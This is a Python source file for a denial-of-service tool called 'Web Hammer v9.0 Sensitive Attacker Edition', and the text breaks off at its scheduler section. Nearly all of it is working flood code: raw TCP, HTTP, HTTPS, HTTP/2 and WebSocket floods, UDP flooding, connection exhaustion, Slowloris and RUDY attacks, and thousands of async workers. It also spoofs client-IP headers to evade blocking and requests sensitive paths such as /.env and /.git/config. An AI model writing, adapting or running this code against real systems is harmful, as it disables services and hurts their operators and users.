#!/usr/bin/env python3
# lang: Python 3.10+
# file: web_hammer.py
# dev: MUBIN BRO
# version: 9.0 SENSITIVE ATTACKER EDITION

import socket, ssl, threading, time, random, sys, os, asyncio, struct, hashlib
from collections import defaultdict

# ══════════════════════════════════════════════════════════════
#  BANNER
# ══════════════════════════════════════════════════════════════

def banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    custom = r"""
    ╔══════════════════════════════════════════════════════════╗
    ║        WEB HAMMER v9.0  ·  😒HELLO🐍             ║
    ║        DEV BY MUBIN BRO  ·  LOOPS               ║
    ╚══════════════════════════════════════════════════════════╝

       ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣤⢶⡶⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⡴⠶⣾⢛⠳⠶⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣤⡴⠶⠛⢻⣷⣥⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⠖⣬⡇⠀⠉⠛⠳⣦⣀⠀⠀⣀⡴⠛⠃⠑⠶⠁⠀⠀⠀⠀⠙⠻⠶⣤⡀⠀⠀⠀⣀⣠⡴⢶⠿⣻⣿⣆⡀⢠⣼⣿⣿⡛⠻⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣾⡏⠀⠤⠂⢷⣤⡀⠉⠛⣾⠛⡀⢀⣰⣆⣀⣀⠀⠀⠈⠁⠀⠀⠀⠈⢙⡗⣚⣛⣉⣤⢈⣿⣷⣾⣿⣿⣿⣾⣟⣿⣿⢿⣀⣼⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣷⣀⠀⠤⠉⠁⣠⣾⡿⠟⠛⠛⠛⠉⠛⠛⠛⠲⣦⡀⢀⡙⡄⣀⠸⣿⣾⠏⠃⠩⣿⣿⢻⣿⣿⣿⣿⣿⣿⣿⢿⣾⡛⣾⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣧⣿⣿⡏⠻⣷⣄⠀⣼⣿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢻⣶⢶⣂⣘⣧⣽⣼⢂⣴⡆⣽⣿⣿⣿⣿⣿⠿⠛⠉⠀⢸⡏⣱⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣯⣻⢿⠃⠀⠈⠻⣶⣿⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⡉⣿⡤⡌⣷⣺⣿⣿⣿⣿⡿⠟⠋⠀⠀⠀⠀⠀⢻⡏⢹⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢿⠉⣼⠀⠀⠀⠀⢸⡿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣷⡝⢿⣿⣿⣿⣿⠿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⢸⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⡷⣿⣄⠀⠀⠀⢸⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣧⣘⢿⣿⢿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣯⣿⣤⣾⣟⠀⠀⠀⣾⢿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡀⡰⣿⡟⢶⠙⣿⣿⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣀⣀⡿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠛⠃⠀⠀⠀⣿⣼⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠰⡷⢾⣿⣿⢘⣷⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠛⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⡄⠀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣟⣼⣿⣷⣿⣿⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢿⣧⠀⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠱⢊⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢿⣯⢡⣀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⣶⣿⡿⣽⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣘⣿⣧⠀⡀⣀⠀⠀⠀⠀⢀⠀⠙⣿⣡⣾⢣⣿⣯⣶⡶⠖⠲⠶⢦⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣯⠬⣿⣄⣀⣀⣀⢀⠀⠀⣀⣀⣠⠶⠖⠛⢹⣿⣿⣿⣷⣷⣤⡟⠛⠛⠀⠀⠀⠚⡽⢻⣿⣾⣧⣿⣿⣿⣷⣿⣷⡶⢿⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⣧⡀⠀⠉⠉⠭⣭⣍⣩⠿⠋⠁⠀⣰⣿⣿⣿⣿⣿⣿⣿⣿⢻⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⢯⣿⣿⡿⠛⠉⢁⡀⣬⢿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣤⠄⠀⢀⡿⠁⠀⠀⢀⡀⠋⠻⢿⣿⡿⣿⣿⣿⣿⣦⣶⣦⣤⣤⣤⣤⣴⣿⣿⣿⠟⠋⠁⠀⣷⣴⣾⠷⡿⠀⠻⣶⠖⠒⠒⣛⣛⠉⠉⠙⠋⠛⠋⠉⠉⠉⣉⣉⣭⡿⠇⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡽⠛⠘⠋⠀⠀⠀⠀⠀⠀⠀⠀⣴⢏⡼⢿⣿⠿⣿⣿⠟⠿⣿⣟⣥⣾⣿⡟⠋⠀⠀⣠⠌⣵⡟⠃⠙⣧⡀⠀⠀⠹⣧⣀⣀⠈⠉⠀⣀⣠⣤⣴⡶⠶⠞⠛⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢀⣤⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣤⠞⠋⣴⣃⡴⠆⠀⣀⠀⠀⠀⠀⠀⠀⠿⠋⠀⠈⠻⢶⣶⣧⣤⣤⠿⠛⠉⠁⠀⢻⣀⠀⠀⠉⣰⡿⠃⠀⠀⠀⠁⠀⠀⠘⠓⠚⠉⠀⠻⠿⣯⣍⡉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢉⣀⣿⣯⣍⡉⠉⠉⠉⠉⠉⠉⠉⠉⠉⠉⠭⠀⠀⢠⡜⢉⣠⠟⠁⠉⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣤⠔⣻⠉⠀⠀⠀⠀⠀⠀⣾⠽⠲⣾⠿⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠓⠶⣤⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠛⠛⠛⠛⠛⠿⠿⠶⠶⣦⣤⣄⣤⣤⣤⣤⣤⣴⣶⣾⣿⠟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⠃⠀⠀⠀⠀⠀⠀⠀⢸⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠳⠶⣦⣤⣀⡀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠉⢉⡿⠁⠀⠀⠀⢠⠄⠀⠠⢴⣦⠀⠀⢀⡄⠀⠀⣴⣸⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠛⠶⢶⣦⣤⣀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡾⠁⠀⠀⣠⠞⠁⠀⠀⠀⠈⠉⠁⠀⠈⠁⠀⠈⣵⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠳⢦⣤⣤⣴⣶⣶⣴⣦⣤⣤⣤⣤⣤⣼⣶⣤⣠⣤⣤⣤⣤⣶⣶⣶⣶⣾⣿⣿⣿⣿⣿⠛⠋⠉
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡾⠃⠀⢀⡾⠋⠀⠀⠀⠀⠀⢀⣀⣤⣤⣶⣶⣿⣿⣿⣿⣦⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣷⠀⠀⠀⠀⠀⠀⠀⠉⠙⠏⠉⠉⠉⠉⠉⠉⠋⠉⠉⠉⠙⠛⠛⠛⠛⠛⠛⠻⣿⣆⠀⢀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⠟⠁⢀⡤⠊⡁⠀⢀⣠⣴⣶⣿⣿⣿⣿⠟⠛⠿⠛⠛⠙⠻⢿⣿⣷⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠛⠛
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡴⠟⣁⠀⠐⢋⣠⣤⣿⣾⣿⡿⠟⠟⠛⠋⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⢿⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠨⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⣠⠞⠉⠙⢳⣶⣿⣿⣯⣥⣾⣿⣿⣿⡿⠿⠛⠛⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠻⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⢻⣦⣀⣠⣾⡿⠟⠛⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⢷⣦⣄⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠘⠿⠿⠟⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⢷⣦⣄⡀⠀⠀⠀⠀⠀⢹⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠻⣷⣦⣀⠀⢀⡀⣽⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠿⣷⣮⡟⠋⠙⠳⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣿⠆⠀⠀⢀⢯⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⢿⣿⣷⣿⡇⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀

          [ MULTI-VECTOR  ·  ADAPTIVE  ·  INFINITE LOOP ]
    """
    print(custom)
    sys.stdout.flush()


# ══════════════════════════════════════════════════════════════
#  GLOBALS
# ══════════════════════════════════════════════════════════════

lock = threading.Lock()
cnt = defaultdict(int)
vector_weights = defaultdict(int)   # adaptive scheduler
stall_flag = threading.Event()      # throttle when target is hurting
ramp_threads = []                   # dynamic thread spawn list

UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Android 14; Mobile; rv:125.0) Gecko/125.0 Firefox/125.0",
    "Mozilla/5.0 (Windows NT 10.0) Edge/124.0.2478.80",
    "curl/8.7.1", "Wget/1.21.4", "python-httpx/0.27.0", "Go-http-client/2.0",
    "Googlebot/2.1", "facebookexternalhit/1.1", "Twitterbot/1.0",
    "Mozilla/5.0 (compatible; bingbot/2.0)", "DuckDuckBot/1.0",
]

PATHS = [
    "/", "/?" + ("x=A" * 300), "/api/v1/users", "/api/v2/data",
    "/search?q=" + ("Z" * 512), "/login", "/admin",
    "/wp-login.php", "/xmlrpc.php", "/wp-admin/admin-ajax.php",
    "/" + "A" * 2048, "/api/graphql", "/oauth/token",
    "/.env", "/.git/config", "/config.php",
    "/api/v3/" + ("x" * 256), "/index.php?id=" + str(random.randint(1, 99999)),
]

METHODS = ["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"]

def bump(k):
    with lock:
        cnt[k] += 1
        vector_weights[k] += 1

def rip():
    return f"{random.randint(1,254)}.{random.randint(0,254)}.{random.randint(0,254)}.{random.randint(1,254)}"

def rua(): return random.choice(UA)
def rpath(): return random.choice(PATHS)
def rmethod(): return random.choice(METHODS)

def rand_token(n=16):
    return hashlib.md5(os.urandom(16)).hexdigest()[:n]


# ══════════════════════════════════════════════════════════════
#  SOCKET & SSL
# ══════════════════════════════════════════════════════════════

def mksock(t=2):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 524288)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 524288)
    s.settimeout(t)
    return s

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
CTX.set_ciphers("ALL:@SECLEVEL=0")

ALPN_H2 = ssl.create_default_context()
ALPN_H2.check_hostname = False
ALPN_H2.verify_mode = ssl.CERT_NONE
ALPN_H2.set_alpn_protocols(["h2", "http/1.1"])


# ══════════════════════════════════════════════════════════════
#  ADAPTIVE HTTP REQUEST BUILDER
# ══════════════════════════════════════════════════════════════

def hreq(host, method="GET", body=None, http2=False):
    t = rand_token(8)
    h = (f"{method} {rpath()}?t={t} HTTP/1.1\r\n"
         f"Host: {host}\r\n"
         f"User-Agent: {rua()}\r\n"
         f"X-Forwarded-For: {rip()}\r\n"
         f"X-Real-IP: {rip()}\r\n"
         f"X-Originating-IP: {rip()}\r\n"
         f"X-Remote-IP: {rip()}\r\n"
         f"X-Remote-Addr: {rip()}\r\n"
         f"X-Client-IP: {rip()}\r\n"
         f"CF-Connecting-IP: {rip()}\r\n"
         f"True-Client-IP: {rip()}\r\n"
         f"X-Request-ID: {rand_token(32)}\r\n"
         f"Referer: https://{host}{rpath()}\r\n"
         f"Accept: text/html,application/xhtml+xml,*/*;q=0.8\r\n"
         f"Accept-Language: en-US,en;q=0.9,fr;q=0.8,de;q=0.7\r\n"
         f"Accept-Encoding: gzip, deflate, br, zstd\r\n"
         f"Cache-Control: no-cache, no-store, must-revalidate\r\n"
         f"Pragma: no-cache\r\n"
         f"DNT: 1\r\n"
         f"Connection: keep-alive\r\n")
    if body:
        h += (f"Content-Type: application/x-www-form-urlencoded\r\n"
              f"Content-Length: {len(body)}\r\n\r\n{body}")
    else:
        h += "\r\n"
    return h.encode()


# ══════════════════════════════════════════════════════════════
#  VECTOR 1 — TCP RAW FLOOD (65KB blast)
# ══════════════════════════════════════════════════════════════

def tcp_flood(host, port):
    p = os.urandom(65535)
    while True:
        try:
            s = mksock(1)
            s.connect((host, port))
            while True:
                s.sendall(p)
                bump("tcp")
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 2 — HTTP/1.1 KEEP-ALIVE FLOOD
# ══════════════════════════════════════════════════════════════

def http_flood(host, port=80):
    while True:
        try:
            s = mksock(3)
            s.connect((host, port))
            while True:
                m = rmethod()
                b = "&".join(f"f{i}={'X' * random.randint(200, 2000)}"
                             for i in range(random.randint(30, 80))) if m in ("POST", "PUT", "PATCH") else None
                r = hreq(host, m, b)
                s.sendall(r)
                bump("http")
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 3 — HTTPS TLS BURN (renegotiation-style)
# ══════════════════════════════════════════════════════════════

def https_flood(host, port=443):
    while True:
        try:
            raw = mksock(3)
            raw.connect((host, port))
            s = CTX.wrap_socket(raw, server_hostname=host)
            m = rmethod()
            b = "data=" + "Z" * random.randint(5000, 16000) if m != "GET" else None
            r = hreq(host, m, b)
            while True:
                s.sendall(r)
                bump("https")
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 4 — HTTP/2 MULTIPLEX FLOOD (ALPN h2)
# ══════════════════════════════════════════════════════════════

def http2_flood(host, port=443):
    # minimal HTTP/2 client preface + settings frame + stream requests
    H2_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
    SETTINGS = b"\x00\x00\x00\x04\x00\x00\x00\x00\x00"  # empty settings
    while True:
        try:
            raw = mksock(4)
            raw.connect((host, port))
            s = ALPN_H2.wrap_socket(raw, server_hostname=host)
            s.sendall(H2_PREFACE + SETTINGS)
            stream_id = 1
            while True:
                # HEADERS frame (type 0x01, flags END_STREAM|END_HEADERS, stream id)
                payload = os.urandom(random.randint(60, 300))
                flags = 0x05
                header = struct.pack(">I", len(payload))[1:] + bytes([0x01, flags]) + struct.pack(">I", stream_id)
                s.sendall(header + payload)
                stream_id += 2
                if stream_id > 0x7FFFFFFF:
                    stream_id = 1
                bump("h2")
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 5 — WEBSOCKET HANDSHAKE + FRAME FLOOD
# ══════════════════════════════════════════════════════════════

def ws_flood(host, port=80, use_ssl=False):
    while True:
        try:
            raw = mksock(3)
            raw.connect((host, port))
            s = CTX.wrap_socket(raw, server_hostname=host) if use_ssl else raw
            key = base64_encode(os.urandom(16))
            req = (f"GET {rpath()} HTTP/1.1\r\n"
                   f"Host: {host}\r\n"
                   f"Upgrade: websocket\r\n"
                   f"Connection: Upgrade\r\n"
                   f"Sec-WebSocket-Key: {key}\r\n"
                   f"Sec-WebSocket-Version: 13\r\n"
                   f"User-Agent: {rua()}\r\n\r\n").encode()
            s.sendall(req)
            while True:
                # 1KB ping frames repeated
                payload = os.urandom(1024)
                frame = bytes([0x89, 0xFE]) + struct.pack(">H", len(payload)) + payload
                s.sendall(frame)
                bump("ws")
        except Exception:
            bump("err")


def base64_encode(b):
    import base64
    return base64.b64encode(b).decode()


# ══════════════════════════════════════════════════════════════
#  VECTOR 6 — UDP AMPLIFICATION (DNS/NTP/MEMCACHED query)
# ══════════════════════════════════════════════════════════════

def udp_amp_flood(host, port):
    # random raw payload — amplify by UDP reflectors if misconfigured
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1)
            for _ in range(500):
                s.sendto(os.urandom(1200), (host, port))
                bump("udp")
            s.close()
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 7 — CONNECTION EXHAUSTION (TIME_WAIT bomb)
# ══════════════════════════════════════════════════════════════

def conn_exhaust(host, port):
    while True:
        try:
            sockets = []
            for _ in range(200):
                try:
                    s = mksock(5)
                    s.connect((host, port))
                    sockets.append(s)
                    bump("conn")
                except Exception:
                    bump("err")
            time.sleep(2)
            for s in sockets:
                try:
                    s.close()
                except Exception:
                    pass
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 8 — SLOWLORIS (unchanged but multi-port)
# ══════════════════════════════════════════════════════════════

def slowloris(host, port, use_ssl=False):
    while True:
        socks = []
        while len(socks) < 1000:
            try:
                s = mksock(10)
                s.connect((host, port))
                if use_ssl:
                    s = CTX.wrap_socket(s, server_hostname=host)
                s.sendall((f"GET {rpath()} HTTP/1.1\r\n"
                           f"Host: {host}\r\n"
                           f"User-Agent: {rua()}\r\n"
                           f"X-Forwarded-For: {rip()}\r\n"
                           f"Accept-Language: en-US\r\n").encode())
                socks.append(s)
            except Exception:
                break
        while socks:
            alive = []
            for s in socks:
                try:
                    s.send(f"X-a: {rip()}\r\n".encode())
                    alive.append(s)
                    bump("slow")
                except Exception:
                    bump("err")
            socks = alive
            time.sleep(10)


# ══════════════════════════════════════════════════════════════
#  VECTOR 9 — RUDY (Content-Length death)
# ══════════════════════════════════════════════════════════════

def rudy(host, port, use_ssl=False):
    while True:
        try:
            s = mksock(90)
            s.connect((host, port))
            if use_ssl:
                s = CTX.wrap_socket(s, server_hostname=host)
            cl = random.randint(500_000_000, 999_999_999)
            s.sendall((f"POST {rpath()} HTTP/1.1\r\n"
                       f"Host: {host}\r\n"
                       f"User-Agent: {rua()}\r\n"
                       f"X-Forwarded-For: {rip()}\r\n"
                       f"Content-Type: application/x-www-form-urlencoded\r\n"
                       f"Content-Length: {cl}\r\n\r\n").encode())
            while True:
                s.send(os.urandom(1))
                bump("rudy")
                time.sleep(20)
        except Exception:
            bump("err")


# ══════════════════════════════════════════════════════════════
#  VECTOR 10 — ASYNC 5000 COROUTINES
# ══════════════════════════════════════════════════════════════

async def _aworker(host, port, sem):
    async with sem:
        try:
            r, w = await asyncio.wait_for(
                asyncio.open_connection(host, port, ssl=CTX if port == 443 else False),
                timeout=3)
            req = hreq(host, rmethod(), None)
            while True:
                w.write(req)
                await w.drain()
                bump("async")
        except Exception:
            bump("err")


async def _aloop(host, port):
    sem = asyncio.Semaphore(5000)
    while True:
        await asyncio.gather(*[
            _aworker(host, port, sem) for _ in range(5000)
        ], return_exceptions=True)


def run_async(host, port):
    while True:
        try:
            asyncio.run(_aloop(host, port))
        except Exception:
            time.sleep(1)


# ══════════════════════════════════════════════════════════════
#  ADAPTIVE SCHEDULER
